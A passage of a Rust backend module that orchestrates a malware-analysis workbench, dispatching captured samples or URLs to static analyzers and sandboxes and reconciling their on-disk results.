//! Payload Workbench orchestrator: run creation, per-analyzer submission
//! dispatch, reconciliation against local-disk results, and child
//! cancel/retry actions. Ported from dashboard/workbench_orchestrator.go.
//!
//! Reconciliation reads results directly off disk (loadXResultsLocal in the
//! Go source), never through the ES mirrors any read-only listing endpoint
//! elsewhere in this tier would use — an ES mirror's import interval would
//! delay or miss the exact transition this exists to catch.
//!
//! Simplifications versus the Go source (also noted in the PR): no
//! `trueSHA256`/`staticAnalysisFor` — ghidra/revdeck submissions use
//! `run.payload_sha256` directly as the request-marker filename, same gap
//! Phase 3a's `payload_paths::resolve_payload_path` already has (a
//! Dionaea capture named by its on-disk MD5 rather than a real SHA-256
//! won't resolve correctly here yet). No cross-process flock on
//! `create_workbench_marker`'s queue-depth check — backend-service-mounted
//! is already a single-instance service by Phase 3a's own tier decision,
//! so the check-then-create race the flock guards against in the
//! multi-replica Go monolith doesn't apply here today; revisit if this
//! service is ever scaled beyond one replica.
//!
//! "deterministic" analyzer submissions run real, synchronous static
//! analysis (payload_static_analysis::analyze — Shannon entropy, IOC
//! extraction, and a small heuristic rule set) and complete immediately,
//! same as Go's submitWorkbenchChild does by calling analyzePayload inline
//! rather than spooling a request marker. Any pre-scanned YARA matches
//! (yara-analysis-v1, populated out of band by the networkless
//! analysis/yara/scanner.py service — see payload_static_analysis's module
//! doc comment) are folded in only on the initial submission path
//! (create_run), which is already async and has an AppState to query ES
//! with; the "retry" action runs through workbench_es::update_run's
//! inherently synchronous CAS-retry closure, which cannot await an ES
//! call, so a retried deterministic child recomputes without the YARA
//! boost — a narrower version of the same gap this file already documents
//! for ghidra/revdeck's trueSHA256 above.

use serde_json::{json, Value};

use crate::host_fs::{host, ListFilter, Root};
use crate::result_envelope;
use crate::payload_kind::PayloadClassification;
use crate::payload_paths::resolve_payload;
use crate::caller_limits::ShareError;
use crate::sandbox_submit::{create_request_marker_with, sandbox_request_root};
use crate::workbench_domain::{self, WorkbenchChild, WorkbenchRun, WorkbenchSelection};
use crate::AppState;

/// Fetches any pre-scanned YARA matches for `hash` out of yara-analysis-v1
/// — the same index payload_detail.rs and worker.rs already read, itself
/// populated by es-results-importer's "yara" source
/// (YARA_RESULTS_DIR/results.json), never computed in this crate. Uses a
/// `match` query rather than `term` on `yara.sha256`: worker.rs's own read
/// of this index avoids an exact-term filter on a hash field too (it scans
/// the 200 most recent hits and compares client-side), suggesting the
/// field's ES mapping isn't reliably `keyword`-typed; `match` degrades
/// gracefully either way. Best-effort: any ES error is treated as "no
/// matches yet" rather than failing the whole deterministic submission.
async fn fetch_yara_matches(es: &crate::es::Es, hash: &str) -> Vec<String> {
    let Ok(result) = es
        .search_index(
            &["yara-analysis-v1"],
            json!({"size": 1, "query": {"match": {"yara.sha256": hash}}}),
        )
        .await
    else {
        return Vec::new();
    };
    result["hits"]["hits"]
        .as_array()
        .and_then(|hits| hits.first())
        .and_then(|hit| hit["_source"]["yara"]["matches"].as_array())
        .map(|matches| matches.iter().filter_map(|m| m.as_str().map(str::to_string)).collect())
        .unwrap_or_default()
}

/// The request spool an analyzer's markers live in (#3582: named by root,
/// so the host gateway can serve it).
fn marker_root(analyzer_id: &str) -> Option<Root> {
    match analyzer_id {
        "ghidra" => Some(Root::GhidraRequests),
        "windows-sandbox" | "browser-check" => Some(sandbox_request_root("windows")),
        "windows-ghosts" => Some(sandbox_request_root("ghosts")),
        "linux-sandbox" => Some(sandbox_request_root("linux")),
        "revdeck" => Some(Root::RevdeckRequests),
        "cape" => Some(Root::CapeRequests),
        _ => None,
    }
}

/// Largest sandbox result the workbench reads to settle a child. #4338
/// addendum 2: a Windows URL run against a real site with TLS interception
/// carries ~300 decoded gateway flows in its result (`netgw.mitm`), 1.6 MB on
/// the proof run; at the old 1 MiB the result was skipped unread and the child
/// stayed "claimed". Only the envelope is parsed (result_envelope).
const MAX_SPOOL_READ_BYTES: u64 = 8 * 1024 * 1024;
/// Largest single Ghidra, Rev·Deck or CAPE result read; the host's own read
/// ceiling. A bigger result is never read at all (#4196): its child fails
/// with the size in the reason instead.
const MAX_RESULT_READ_BYTES: u64 = 32 << 20;

/// The top-level result fields the reconcile reads, for every analyzer. The
/// rest of a result (CAPE's call trace, Ghidra's function list) is skipped by
/// the parser, never built (`result_envelope`, #4196).
const RESULT_FIELDS: &[(&str, result_envelope::Field)] = &[
    ("exit_status", result_envelope::Field::Keep),
    ("error", result_envelope::Field::Keep),
    ("completed_at", result_envelope::Field::Keep),
    ("requested_at", result_envelope::Field::Keep),
    ("score", result_envelope::Field::Keep),
    ("category", result_envelope::Field::Keep),
    ("functions", result_envelope::Field::Count),
    ("imports", result_envelope::Field::Count),
    ("findcrypt", result_envelope::Field::Count),
    ("signatures", result_envelope::Field::Count),
    ("revdeck", result_envelope::Field::Pick(&["workflow", "status", "tool_calls"])),
    // #4225: the statictools-only result's counts.
    ("capa_capabilities", result_envelope::Field::Keep),
    ("floss_strings", result_envelope::Field::Keep),
    ("static_coverage", result_envelope::Field::Keep),
    ("format", result_envelope::Field::Keep),
];

/// The sandbox result fields the reconcile reads (Linux, Windows, ghosts).
const SANDBOX_FIELDS: &[(&str, result_envelope::Field)] = &[
    ("sha256", result_envelope::Field::Keep),
    ("job", result_envelope::Field::Keep),
    ("run_status", result_envelope::Field::Keep),
    ("timeout_reason", result_envelope::Field::Keep),
    ("exit_status", result_envelope::Field::Keep),
    ("failure_reason", result_envelope::Field::Keep),
    ("requested_at", result_envelope::Field::Keep),
    ("completed_at", result_envelope::Field::Keep),
    ("risk_score", result_envelope::Field::Keep),
    ("risk_level", result_envelope::Field::Keep),
    ("techniques", result_envelope::Field::Count),
    // #4221: which route produced it ("browser-check" for the Browser-only
    // check; absent on older results, which are all Windows sandbox runs).
    ("route", result_envelope::Field::Keep),
    // The workbench run the result was made for, when the runner records it.
    ("run_id", result_envelope::Field::Keep),
    // APIARY#4582: where the Linux export kept it before it had a top-level
    // `run_id`: the request's own options.
    (
        "run_options",
        result_envelope::Field::Nested(&[(
            "requested",
            result_envelope::Field::Nested(&[("run_id", result_envelope::Field::Keep)]),
        )]),
    ),
];

/// APIARY#4582: the workbench run a sandbox result or queue job names, if any:
/// the top-level `run_id`, else the one in the request's options.
pub(crate) fn named_run_id(value: &Value) -> Option<&str> {
    [&value["run_id"], &value["run_options"]["requested"]["run_id"], &value["run_options"]["run_id"]]
        .into_iter()
        .filter_map(Value::as_str)
        .find(|id| !id.is_empty())
}

/// APIARY#4582: whether a sandbox result or queue job may belong to `run_id`.
/// The routes whose request marker carries the run id (Linux, Android, Windows,
/// the Browser-only check) record it in their result and queue job, so only
/// their own run's result or job counts: a result for the same sample made for
/// another run, or by a capture queued without a run, never completes this one.
/// The GHOSTS route writes an empty marker, so its results name no run and are
/// matched by sample and time as before.
fn belongs_to_run(value: &Value, run_id: &str, analyzer_id: &str) -> bool {
    match named_run_id(value) {
        Some(named) => named == run_id,
        None => analyzer_id == "windows-ghosts",
    }
}

/// One result read at a time in this process (#4196). The reconcile runs in
/// the sweep and in every request that opens or acts on a run, each on its
/// own runtime thread; without this, N concurrent reads hold N bodies of up
/// to MAX_RESULT_READ_BYTES at once.
static RESULT_READ_GATE: std::sync::Mutex<()> = std::sync::Mutex::new(());

/// What the reconcile learned from one `{sha256}{suffix}` result file.
#[derive(Debug, PartialEq)]
enum NamedResult {
    /// No result (absent, unreadable, or not a JSON object).
    Absent,
    /// A result above MAX_RESULT_READ_BYTES, left unread. `modified` is the
    /// file's mtime (RFC 3339), so an old oversized result does not fail a
    /// child created after it.
    TooLarge { size: u64, modified: String },
    /// The result's envelope (RESULT_FIELDS only), with `sha256` from the name.
    Found(Value),
}

/// One `{sha256}{suffix}` result from `root`, read by name, with `sha256`
/// taken from the name. Only the result of a child the reconcile is still
/// waiting on is read: a sweep over the whole spool re-read every result each
/// pass and skipped any file above the per-file cap, so a Ghidra result over
/// MAX_SPOOL_READ_BYTES never reconciled and its run stayed queued.
///
/// #4196: the size is checked before the body is read, and only the envelope
/// is parsed. A result over the cap used to be read as its first 32 MiB,
/// parsed into a full tree that could never complete, and read again on the
/// next pass, so its child never left `running`.
fn read_named_result(root: Root, suffix: &str, sha: &str) -> NamedResult {
    if !crate::payload_paths::is_valid_hash(sha) {
        return NamedResult::Absent;
    }
    let name = format!("{sha}{suffix}");
    let Ok(entry) = host().stat(root, &name) else {
        return NamedResult::Absent;
    };
    if entry.is_dir {
        return NamedResult::Absent;
    }
    named_result_from(entry.size, entry.modified_ms, sha, || host().read(root, &name, MAX_RESULT_READ_BYTES))
}

/// The decision half of read_named_result, separate so it is testable
/// without a spool: `read` is called only for a result within the cap, and
/// only under RESULT_READ_GATE.
fn named_result_from(
    size: u64,
    modified_ms: Option<i64>,
    sha: &str,
    read: impl FnOnce() -> std::io::Result<(Vec<u8>, u64)>,
) -> NamedResult {
    if size > MAX_RESULT_READ_BYTES {
        return too_large(size, modified_ms);
    }
    let _gate = RESULT_READ_GATE.lock().unwrap_or_else(|poisoned| poisoned.into_inner());
    let Ok((body, size)) = read() else {
        return NamedResult::Absent;
    };
    if size > MAX_RESULT_READ_BYTES {
        // Grew between the stat and the read.
        return too_large(size, modified_ms);
    }
    named_result_from_body(&body, sha).map_or(NamedResult::Absent, NamedResult::Found)
}

impl NamedResult {
    fn found(self) -> Option<Value> {
        match self {
            NamedResult::Found(value) => Some(value),
            _ => None,
        }
    }
}

/// An envelope count (`result_envelope::Field::Count`), or an array's length.
fn count(value: &Value) -> u64 {
    value.as_u64().or_else(|| value.as_array().map(|a| a.len() as u64)).unwrap_or(0)
}

fn too_large(size: u64, modified_ms: Option<i64>) -> NamedResult {
    let modified = modified_ms
        .and_then(chrono::DateTime::from_timestamp_millis)
        .map(|at| at.to_rfc3339())
        .unwrap_or_default();
    NamedResult::TooLarge { size, modified }
}

/// The parse half of read_named_result, separate so it is testable without a spool.
fn named_result_from_body(body: &[u8], sha: &str) -> Option<Value> {
    let mut map = result_envelope::parse(body, RESULT_FIELDS)?;
    map.insert("sha256".into(), json!(sha));
    Some(Value::Object(map))
}

/// The failure a child gets for a result too large to read (#4196).
fn too_large_reason(size: u64) -> String {
    format!(
        "result file is {} MiB, above the {} MiB the workbench reads; the analyzer must bound its result",
        size.div_ceil(1 << 20),
        MAX_RESULT_READ_BYTES >> 20
    )
}

/// Applies an oversized result to `child` when it belongs to this child
/// (written no earlier than the child was created). Returns whether it did.
fn fail_on_oversized(child: &mut WorkbenchChild, result: &NamedResult, now: &str) -> bool {
    let NamedResult::TooLarge { size, modified } = result else {
        return false;
    };
    if !result_after(modified, &child.created_at) {
        return false;
    }
    child.updated_at = now.to_string();
    child.cancelable = false;
    child.state = "failed".into();
    child.reason = too_large_reason(*size);
    child.retryable = child.attempts <= child.options.retry_limit;
    true
}

fn sandbox_results_roots() -> Vec<Root> {
    host().distinct_configured(&[Root::SandboxResults, Root::WindowsSandboxResults, Root::GhostsSandboxResults])
}

fn sandbox_request_roots() -> Vec<Root> {
    host().distinct_configured(&[
        sandbox_request_root("linux"),
        sandbox_request_root("windows"),
        sandbox_request_root("ghosts"),
    ])
}

/// loadSandboxResultsLocal: `linux-*.json`/`windows-*.json` across every
/// configured backend's results dir, deduplicated by `job` (first
/// directory wins, mirrors Go). Also computes `incomplete` the same way
/// normalizeSandboxResult does, since the source JSON doesn't carry it
/// (Go's own json:"-" tag).
fn local_sandbox_results() -> Vec<Value> {
    let mut rows = Vec::new();
    let mut seen = std::collections::HashSet::new();
    let filter = ListFilter { suffix: ".json".into(), ..Default::default() }.with_content(MAX_SPOOL_READ_BYTES);
    for root in sandbox_results_roots() {
        let Ok(entries) = host().list(root, &filter) else {
            continue;
        };
        for entry in entries {
            if !(entry.name.starts_with("linux-") || entry.name.starts_with("windows-")) {
                continue;
            }
            // Envelope only (#4196): the timeline and event lists are never built.
            let Some(mut value) = entry
                .content
                .as_deref()
                .and_then(|body| result_envelope::parse(body, SANDBOX_FIELDS))
                .map(Value::Object)
            else {
                continue;
            };
            let sha = value["sha256"].as_str().unwrap_or("").to_string();
            let job = value["job"].as_str().unwrap_or("").to_string();
            if !crate::payload_paths::is_valid_hash(&sha)
                || job.is_empty()
                || !seen.insert(job.clone())
            {
                continue;
            }
            let run_status = value["run_status"].as_str().unwrap_or("").to_string();
            let timeout_reason = value["timeout_reason"].as_str().unwrap_or("");
            let exit_status = value["exit_status"].as_str().unwrap_or("");
            let incomplete = run_status == "failed"
                || !timeout_reason.is_empty()
                || matches!(exit_status, "unknown" | "guest-no-result" | "host-timeout");
            if let Value::Object(ref mut map) = value {
                map.insert("incomplete".into(), json!(incomplete));
            }
            rows.push(value);
        }
    }
    rows
}

/// loadSandboxStatus: merges every configured backend's status.json
/// (worker_state ranked idle < running < stale, counts summed, jobs
/// concatenated) plus a handoff scan of every request dir (*.request
/// files, stale if the oldest is >5min old).
fn sandbox_status() -> Value {
    fn rank(state: &str) -> i32 {
        match state {
            "idle" => 1,
            "running" => 2,
            "stale" => 3,
            _ => 0,
        }
    }
    #[derive(Default)]
    struct SandboxCounts {
        queued: i64,
        running: i64,
        completed: i64,
        failed: i64,
    }
    let mut worker_state = String::new();
    let mut counts = SandboxCounts::default();
    let mut jobs = Vec::new();
    for root in sandbox_results_roots() {
        match host().read_json(root, "status.json", MAX_SPOOL_READ_BYTES) {
            Some(value) => {
                let state = value["worker_state"].as_str().unwrap_or("").to_string();
                counts.queued += value["counts"]["queued"].as_i64().unwrap_or(0);
                counts.running += value["counts"]["running"].as_i64().unwrap_or(0);
                counts.completed += value["counts"]["completed"].as_i64().unwrap_or(0);
                counts.failed += value["counts"]["failed"].as_i64().unwrap_or(0);
                if let Some(more) = value["jobs"].as_array() {
                    jobs.extend(more.iter().cloned());
                }
                if rank(&state) > rank(&worker_state) {
                    worker_state = state;
                }
            }
            None if worker_state.is_empty() => worker_state = "unavailable".into(),
            None => {}
        }
    }
    let mut handoff = 0i64;
    let mut handoff_old = false;
    let requests = ListFilter { suffix: ".request".into(), ..Default::default() };
    for root in sandbox_request_roots() {
        let Ok(entries) = host().list(root, &requests) else {
            continue;
        };
        for entry in entries {
            handoff += 1;
            if entry.age().is_some_and(|age| age > std::time::Duration::from_secs(300)) {
                handoff_old = true;
            }
        }
    }
    json!({
        "worker_state": worker_state,
        "counts": {"queued": counts.queued, "running": counts.running, "completed": counts.completed, "failed": counts.failed},
        "handoff": handoff,
        "handoff_stale": handoff_old,
        "jobs": jobs,
    })
}

fn result_after(value: &str, threshold: &str) -> bool {
    let (Ok(value), Ok(threshold)) = (
        chrono::DateTime::parse_from_rfc3339(value),
        chrono::DateTime::parse_from_rfc3339(threshold),
    ) else {
        return false;
    };
    value >= threshold - chrono::Duration::seconds(1)
}

/// submitWorkbenchChild: dispatches one child to its analyzer's spool.
/// Mutates `child` in place; Err sets a caller-visible reason without
/// aborting the whole run (the caller records it on the child as `failed`).
fn submit_child(
    hash: &str,
    classification: &PayloadClassification,
    child: &mut WorkbenchChild,
    yara_matches: &[String],
    marker_run: &crate::run_options::MarkerRun,
) -> Result<(), String> {
    // #4102: the sandbox routes hand their normalized run options to the runner
    // in the request marker (#4220: with the run id and the recording's expiry).
    // Other routes write an empty marker, as before.
    let run_body = |route: &str| {
        let options = child.run_options.clone().unwrap_or_default();
        crate::run_options::marker_body(route, hash, &options, marker_run)
    };
    let now = chrono::Utc::now().to_rfc3339();
    child.updated_at = now;
    match child.analyzer_id.as_str() {
        "deterministic" => {
            let payload = resolve_payload(hash).map_err(|_| "deterministic analysis failed".to_string())?;
            let (data, real_size) = crate::payload_static_analysis::read_bounded(&payload)
                .map_err(|_| "deterministic analysis failed".to_string())?;
            let result =
                crate::payload_static_analysis::analyze(&data, real_size, yara_matches.to_vec());
            child.state = "completed".into();
            child.result_url = format!("/payload-analysis/{hash}");
            child.result = serde_json::to_value(&result).unwrap_or(serde_json::Value::Null);
            child.summary = format!(
                "risk {}/100 ({}); {} IOC(s); {} rule match(es)",
                result.risk_score,
                result.risk_level,
                result.iocs.len(),
                result.rules.len()
            );
            child.retryable = false;
            child.cancelable = false;
            Ok(())
        }
        "ghidra" => {
            crate::caller_limits::queue_ghidra(&marker_run.owner, hash, || create_marker(Root::GhidraRequests, hash))
                .map_err(|refused| match refused {
                    ShareError::Full => refused.to_string(),
                    ShareError::Queue(e) => format!("Ghidra request spool unavailable: {e}"),
                })?;
            child.target_hash = hash.to_string();
            child.state = "queued".into();
            child.reason = "waiting for the host-side Ghidra worker".into();
            child.cancelable = true;
            Ok(())
        }
        "linux-sandbox" => {
            // #4182: a URL run opens the URL in the desktop guest's browser.
            let url_run = marker_run.url.is_some();
            if !url_run && (classification.platform == "Windows" || !classification.dynamic) {
                return Err("payload is not compatible with the Linux sandbox".into());
            }
            // #4182: an APK runs only on the Android guest, and the Android guest only runs APKs.
            let guest = child.run_options.as_ref().map(|o| o.guest_image.as_str()).unwrap_or("default");
            if let Some(reason) = crate::run_options::linux_guest_payload_refusal(guest, &classification.code) {
                return Err(reason);
            }
            create_marker_with_body(sandbox_request_root("linux"), hash, &run_body("linux-sandbox"))
                .map_err(|e| format!("Linux sandbox request spool unavailable: {e}"))?;
            child.state = "queued".into();
            child.reason = "waiting for the Linux sandbox handoff".into();
            child.cancelable = true;
            Ok(())
        }
        "windows-sandbox" | "browser-check" => {
            // #4221: a URL run needs no sample; the host opens the URL in the
            // guest's browser. The Browser-only check takes URLs only.
            let url_run = marker_run.url.is_some();
            if !url_run && !crate::payload_kind::opens_in_windows_guest(classification) {
                return Err("payload is not compatible with the Windows sandbox".into());
            }
            if child.analyzer_id == "browser-check" && !url_run {
                return Err("the Browser-only check opens a URL; it does not take a file".into());
            }
            create_marker_with_body(sandbox_request_root("windows"), hash, &run_body(&child.analyzer_id))
                .map_err(|e| format!("Windows sandbox request spool unavailable: {e}"))?;
            child.state = "queued".into();
            child.reason = "waiting for the Windows sandbox handoff".into();
            child.cancelable = true;
            Ok(())
        }
        "statictools" => {
            // #4225: drained by the host's Ghidra worker without Ghidra.
            create_named_marker(Root::GhidraRequests, &format!("{hash}{STATICTOOLS_SUFFIX}"), "")
                .map_err(|e| format!("statictools request spool unavailable: {e}"))?;
            child.target_hash = hash.to_string();
            child.state = "queued".into();
            child.reason = "waiting for the host-side statictools drain".into();
            child.cancelable = true;
            Ok(())
        }
        "windows-ghosts" => {
            if classification.platform != "Windows" || !classification.dynamic {
                return Err("payload is not compatible with the Windows detonation route".into());
            }
            // The marker names its run, so a second run of the target is
            // refused while it waits and a cancel removes this run's own.
            create_marker_with_body(sandbox_request_root("ghosts"), hash, &run_body("windows-ghosts"))
                .map_err(|e| format!("GHOSTS sandbox request spool unavailable: {e}"))?;
            child.target_hash = hash.to_string();
            child.state = "queued".into();
            child.reason = "waiting for the WAN-permitted GHOSTS sandbox handoff".into();
            child.cancelable = true;
            Ok(())
        }
        "revdeck" => {
            create_marker(Root::RevdeckRequests, hash)
                .map_err(|e| format!("Rev\u{b7}Deck request spool unavailable: {e}"))?;
            child.target_hash = hash.to_string();
            child.state = "queued".into();
            child.reason = "waiting for the host-side Rev\u{b7}Deck drain".into();
            child.cancelable = true;
            Ok(())
        }
        "cape" => {
            if classification.platform != "Windows" || !classification.dynamic {
                return Err("payload is not compatible with the CAPE sandbox".into());
            }
            create_marker_with_body(Root::CapeRequests, hash, &run_body("cape"))
                .map_err(|e| format!("CAPE request spool unavailable: {e}"))?;
            child.target_hash = hash.to_string();
            child.state = "queued".into();
            child.reason = "waiting for the host-side CAPE worker".into();
            child.cancelable = true;
            Ok(())
        }
        _ => Err("analyzer adapter is not implemented".to_string()),
    }
}

/// A stage that gave no answer has no count, and is not a zero (#4667).
fn statictools_summary(result: &serde_json::Value) -> String {
    let counted = |key: &str, what: &str, tool: &str| match result[key].as_i64() {
        Some(n) => format!("{n} {what}"),
        None => format!("no {tool} result"),
    };
    let mut summary = format!(
        "{}; {}; format {}",
        counted("capa_capabilities", "capa capabilit(ies)", "capa"),
        counted("floss_strings", "FLOSS string(s)", "FLOSS"),
        result["format"].as_str().unwrap_or("unknown")
    );
    if result["static_coverage"] == "partial" {
        summary.push_str("; partial: a tool failed or could not be refreshed");
    }
    summary
}

/// #4225: a statictools request in the Ghidra spool.
pub const STATICTOOLS_SUFFIX: &str = ".statictools";

/// A marker with its own name (not `<hash>.request`), queue-capped the same way.
fn create_named_marker(root: Root, name: &str, body: &str) -> Result<(), String> {
    if !host().configured(root) {
        return Err("backend is not configured".into());
    }
    let pending = host().list(root, &ListFilter::files_with_suffix(STATICTOOLS_SUFFIX)).map(|e| e.len()).map_err(|e| e.to_string())?;
    if pending >= workbench_domain::MAX_QUEUE_DEPTH {
        return Err("queue capacity reached".into());
    }
    host().create_new_with(root, name, body.as_bytes()).map(|_| ()).map_err(|e| e.to_string())
}

/// createWorkbenchMarker: queue-depth-capped marker creation (no
/// cross-process flock — see module doc comment).
fn create_marker(root: Root, hash: &str) -> Result<(), String> {
    create_marker_with_body(root, hash, "")
}

/// create_marker with the request body the runner reads (#4102). An empty
/// body writes the empty marker every route used before.
fn create_marker_with_body(root: Root, hash: &str, body: &str) -> Result<(), String> {
    if !host().configured(root) || !crate::payload_paths::is_valid_hash(hash) {
        return Err("backend is not configured".into());
    }
    let pending = host()
        .list(root, &ListFilter::files_with_suffix(".request"))
        .map(|entries| entries.len())
        .map_err(|e| e.to_string())?;
    if pending >= workbench_domain::MAX_QUEUE_DEPTH {
        return Err("queue capacity reached".into());
    }
    if body.is_empty() {
        return create_request_marker_with(root, hash, body);
    }
    // A marker carries this run's options. One already waiting for the same
    // target would run with its own options and this run would wait on its
    // result, so the second one is refused instead of silently merged.
    match host().create_new_with(root, &format!("{hash}.request"), body.as_bytes()) {
        Ok(true) => Ok(()),
        Ok(false) => Err("a run of this target is already waiting on this route with its own options; queue this one once it has started".into()),
        Err(error) => Err(format!("request spool unavailable: {error}")),
    }
}

pub struct CreateRunRequest {
    pub payload_sha256: String,
    /// #4221: a URL target instead of a stored sample, and what to do with it.
    pub target_url: String,
    pub url_mode: String,
    /// #4223: the tools collection.
    pub tools: Vec<crate::run_tools::ToolRef>,
    pub owner: String,
    pub recipe_id: String,
    pub recipe_revision: i64,
    pub recipe_name: String,
    pub analyzers: Vec<WorkbenchSelection>,
    pub privacy: crate::run_options::RunPrivacy,
    /// apiary-dashboard#683: the run this one repeats (run_again.rs). Its
    /// analyzers and recipe are taken as they were, and the new run is
    /// refused if anything about them would differ.
    pub repeats: Option<Box<WorkbenchRun>>,
}

pub enum CreateRunError {
    Validation(String),
    /// The account has started as many runs as it may for now.
    Limited(crate::caller_limits::Limited),
    NotFound,
    Storage(anyhow::Error),
}

pub async fn create_run(
    state: &AppState,
    request: CreateRunRequest,
) -> Result<(WorkbenchRun, bool), CreateRunError> {
    // #4221: a URL run is checked here (run_target.rs; never fetched) and keyed
    // by the URL's hash; a file run by its sample.
    let url_target = if request.target_url.trim().is_empty() {
        None
    } else {
        if !request.payload_sha256.trim().is_empty() {
            return Err(CreateRunError::Validation("a run analyzes a sample or a URL, not both".into()));
        }
        Some(crate::run_target::url_target(&request.target_url, &request.url_mode).map_err(CreateRunError::Validation)?)
    };
    let (hash, classification) = match &url_target {
        Some(target) => (target.sha256.clone(), workbench_domain::url_classification()),
        None => {
            // #4030: a run opened by a Dionaea MD5 is keyed by the SHA-256 copy, so the
            // Ghidra and sandbox request markers carry the key those workers accept.
            let hash = crate::payload_paths::canonical_key(request.payload_sha256.trim()).to_lowercase();
            if !crate::payload_paths::is_valid_hash(&hash) {
                return Err(CreateRunError::Validation("invalid payload hash".into()));
            }
            let payload = resolve_payload(&hash).map_err(|_| CreateRunError::NotFound)?;
            let (classification, ..) = crate::payload_paths::classify_captured(&payload)
                .map_err(|_| CreateRunError::Validation("captured payload is unreadable".into()))?;
            (hash, classification)
        }
    };
    let url_run = url_target.is_some();

    let repeats = request.repeats.as_deref();
    let (mut selections, recipe_id, recipe_revision, recipe_name) = if let Some(old) = repeats {
        (crate::run_again::selections_of(old), old.recipe_id.clone(), old.recipe_revision, old.recipe_name.clone())
    } else if !request.recipe_id.is_empty() {
        let recipe = crate::workbench_es::recipe(
            &state.es,
            &request.recipe_id,
            request.recipe_revision,
            &request.owner,
        )
        .await
        .ok_or(CreateRunError::NotFound)?;
        (recipe.analyzers, recipe.id, recipe.revision, recipe.name)
    } else {
        let name = if request.recipe_name.trim().is_empty() {
            "One-off analysis".to_string()
        } else {
            request.recipe_name
        };
        (request.analyzers, "one-off".to_string(), 1, name)
    };
    selections =
        workbench_domain::validate_selections(selections).map_err(CreateRunError::Validation)?;
    // #4102: each route's run options are checked against that route's
    // capabilities and bounds, for this sample, before anything is queued.
    let pe_executable = classification.code == "pe-exe";
    for selection in &mut selections {
        selection.run = crate::run_options::normalize_target(
            &selection.analyzer_id,
            pe_executable,
            url_run,
            selection.run.clone(),
        )
        .map_err(CreateRunError::Validation)?;
    }
    // #4338: each sandbox route's automation profile is resolved now and its
    // actions embedded, so the run never depends on a profile changing later;
    // the profile's companion analyzers join the run where they apply.
    let wanted: Vec<String> = selections.iter().map(|s| s.run.automation_profile.clone()).filter(|p| !p.is_empty()).collect();
    if !wanted.is_empty() {
        let profiles = crate::automation_profiles::list(&state.es).await.map_err(CreateRunError::Storage)?;
        let ty = crate::automation_profiles::payload_type(&classification.code, &classification.category, &classification.label, url_run);
        let mut add: Vec<String> = Vec::new();
        for selection in &mut selections {
            let reference = selection.run.automation_profile.clone();
            if reference.is_empty() {
                continue;
            }
            let profile = if reference == "auto" {
                ty.and_then(|ty| crate::automation_profiles::default_for(&profiles, ty))
            } else {
                Some(profiles.iter().find(|p| p.id == reference).ok_or_else(|| CreateRunError::Validation(format!("automation profile {reference} not found")))?)
            };
            let Some(profile) = profile else {
                selection.run.automation_profile.clear();
                continue;
            };
            selection.run.automation_profile = profile.id.clone();
            selection.run.automation = repeats
                .and_then(|old| crate::run_again::automation_of(old, &selection.analyzer_id))
                .or_else(|| Some(profile.spec()));
            // The Linux guest's automated user is its interaction module.
            if selection.analyzer_id == crate::run_options::LINUX_ROUTE && selection.run.interactivity == "default" {
                selection.run.interactivity = "automated".into();
            }
            // A repeated run has its companions among its own analyzers.
            if repeats.is_none() {
                add.extend(profile.analyzers_after.iter().cloned());
            }
        }
        let registry = workbench_domain::registry(&classification);
        for id in add {
            if selections.iter().any(|s| s.analyzer_id == id) || selections.len() >= 5 {
                continue;
            }
            let usable = workbench_domain::analyzer_by_id(&registry, &id).is_some_and(|a| a.applicable && a.available);
            if usable {
                selections.push(WorkbenchSelection { analyzer_id: id, ..Default::default() });
            }
        }
        selections = workbench_domain::validate_selections(selections).map_err(CreateRunError::Validation)?;
    }
    // #4221: the Browser-only check and the Windows sandbox share one guest
    // and one request marker per target.
    if selections.iter().any(|s| s.analyzer_id == "browser-check") && selections.iter().any(|s| s.analyzer_id == "windows-sandbox") {
        return Err(CreateRunError::Validation("the Browser-only check and the Windows sandbox share one guest; pick one".into()));
    }
    // #4223: a tools collection goes only to routes that place it in their
    // guest; every other selected detonation route refuses it by name.
    let tools = if request.tools.is_empty() {
        Vec::new()
    } else {
        let dir = crate::upload_store::dir_from_env(crate::upload_store::TOOLS_DIR_ENV, crate::upload_store::DEFAULT_TOOLS_DIR);
        let tools = crate::run_tools::validate(&request.tools, &dir).map_err(CreateRunError::Validation)?;
        let takers: Vec<&str> = selections.iter().map(|s| s.analyzer_id.as_str()).filter(|id| crate::run_tools::route_takes_tools(id)).collect();
        if takers.is_empty() {
            return Err(CreateRunError::Validation("a tools collection needs the Windows or the Linux sandbox".into()));
        }
        if let Some(other) = selections.iter().find(|s| crate::run_options::route_spec(&s.analyzer_id).is_some() && !crate::run_tools::route_takes_tools(&s.analyzer_id)) {
            return Err(CreateRunError::Validation(format!("{} cannot place a tools collection into its guest; untick it or remove the tools", other.analyzer_id)));
        }
        tools
    };
    // #4102 phase 3: a network mode is accepted only while the host's probe
    // says its gate and first-use isolation probe have passed (and, #4227, a
    // guest image only while its golden image is verified).
    let readiness = crate::analyzer_readiness::load();
    for selection in &selections {
        crate::run_options::check_network_live(&selection.analyzer_id, &selection.run, readiness.as_ref(), chrono::Utc::now())
            .map_err(CreateRunError::Validation)?;
        // #4227: the same for the guest image of a route with several.
        crate::run_options::check_guest_image_live(&selection.analyzer_id, &selection.run, readiness.as_ref(), chrono::Utc::now())
            .map_err(CreateRunError::Validation)?;
    }
    // #4221/#4224: the browser, locale and software set must be on the chosen
    // image (its build-time inventory); "default" browser becomes the image's.
    for selection in &mut selections {
        crate::run_options::check_inventory_live(&selection.analyzer_id, &mut selection.run, url_run, readiness.as_ref(), chrono::Utc::now())
            .map_err(CreateRunError::Validation)?;
    }
    if let Some(old) = repeats {
        crate::run_again::unchanged(old, &selections).map_err(CreateRunError::Validation)?;
    }
    let privacy = crate::run_options::normalize_privacy(request.privacy.clone())
        .map_err(CreateRunError::Validation)?;

    // A URL's mode and a tools collection make a different run of the same target.
    let key_material = match (&url_target, tools.is_empty()) {
        (None, true) => hash.clone(),
        (url, _) => format!(
            "{hash}|{}|{}",
            url.as_ref().map(|u| u.mode.as_str()).unwrap_or(""),
            tools.iter().map(|t| format!("{}:{}", t.sha256, t.name)).collect::<Vec<_>>().join(",")
        ),
    };
    let idempotency = workbench_domain::idempotency_key(
        &key_material,
        &recipe_id,
        recipe_revision,
        &request.owner,
        &selections,
        &privacy,
    );
    // #4582: an identical submit is the same run only while it is in flight
    // and within a short window (a double click, a retried request). Any other
    // submit of the same sample and options is a new run with its own id, so
    // it is queued and executed rather than answered with an older run's
    // result.
    let windows = workbench_domain::submit_windows(chrono::Utc::now().timestamp());
